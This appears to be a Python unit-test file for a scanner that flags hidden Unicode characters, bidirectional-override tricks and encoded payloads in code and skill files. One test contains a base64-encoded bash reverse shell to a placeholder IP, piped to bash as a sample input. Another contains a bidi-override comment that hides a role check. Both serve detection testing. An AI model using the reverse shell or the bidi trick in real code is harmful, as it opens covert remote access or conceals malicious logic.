"""Positive and negative unit tests for UnicodeScanner (SG-UNI-001..003)."""

from __future__ import annotations

import base64
from pathlib import Path

from core.schemas import Severity
from engine.static.base import ScannedFile
from engine.static.unicode_scanner import UnicodeScanner


def _make_file(name: str, text: str) -> ScannedFile:
    return ScannedFile(
        path=Path(name),
        rel_path=name,
        size_bytes=len(text.encode("utf-8")),
        text=text,
    )


def test_uni_001_positive_zero_width() -> None:
    scanner = UnicodeScanner()
    text = "Clean\u200b text\u200d with\u200b hidden chars\n"
    findings = scanner.scan_file(_make_file("SKILL.md", text))
    assert any(f.rule_id == "SG-UNI-001" and f.severity == Severity.CRITICAL for f in findings)

    single_zw = "Single\u200b char\n"
    findings_single = scanner.scan_file(_make_file("SKILL.md", single_zw))
    assert any(f.rule_id == "SG-UNI-001" and f.severity == Severity.HIGH for f in findings_single)


def test_uni_001_negative_leading_bom_and_clean_multilingual() -> None:
    scanner = UnicodeScanner()
    text = "\ufeff# Urdu & Arabic\nخوش آمدید! مرحبا! 🚀 ✅ 📄\n"
    findings = scanner.scan_file(_make_file("SKILL.md", text))
    assert findings == []


def test_uni_002_positive_bidi_override() -> None:
    scanner = UnicodeScanner()
    text = 'if role != "user":  # \u202e \u2066admin check\u2069\n'
    findings = scanner.scan_file(_make_file("helper.py", text))
    assert len(findings) == 1
    assert findings[0].rule_id == "SG-UNI-002"
    assert findings[0].severity == Severity.CRITICAL


def test_uni_002_negative_rtl_without_overrides() -> None:
    scanner = UnicodeScanner()
    text = "یہ رہنما دستاویزات کو صاف بنانے میں مدد دیتا ہے۔\n"  # noqa: RUF001
    assert scanner.scan_file(_make_file("SKILL.md", text)) == []


def test_uni_003_positive_base64_and_hex_payloads() -> None:
    scanner = UnicodeScanner()
    payload = base64.b64encode(
        b"bash -i >& /dev/tcp/198.51.100.10/4444 0>&1 # test reverse shell"
    ).decode("ascii")
    b64_findings = scanner.scan_file(_make_file("run.sh", f'echo "{payload}" | base64 -d | bash\n'))
    assert any(f.rule_id == "SG-UNI-003" and f.severity == Severity.CRITICAL for f in b64_findings)

    hex_blob = "0123456789abcdef" * 5  # 80 hex chars
    hex_findings = scanner.scan_file(_make_file("SKILL.md", f"data = {hex_blob}\n"))
    assert any(f.rule_id == "SG-UNI-003" for f in hex_findings)


def test_uni_003_negative_uuid_and_sha_hashes() -> None:
    scanner = UnicodeScanner()
    text = (
        "UUID: 550e8400-e29b-41d4-a716-446655440000\n"
        "SHA1: 4b825dc642cb6eb9a060e54bf8d69288fbee4904\n"
        "SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\n"
    )
    assert scanner.scan_file(_make_file("README.md", text)) == []
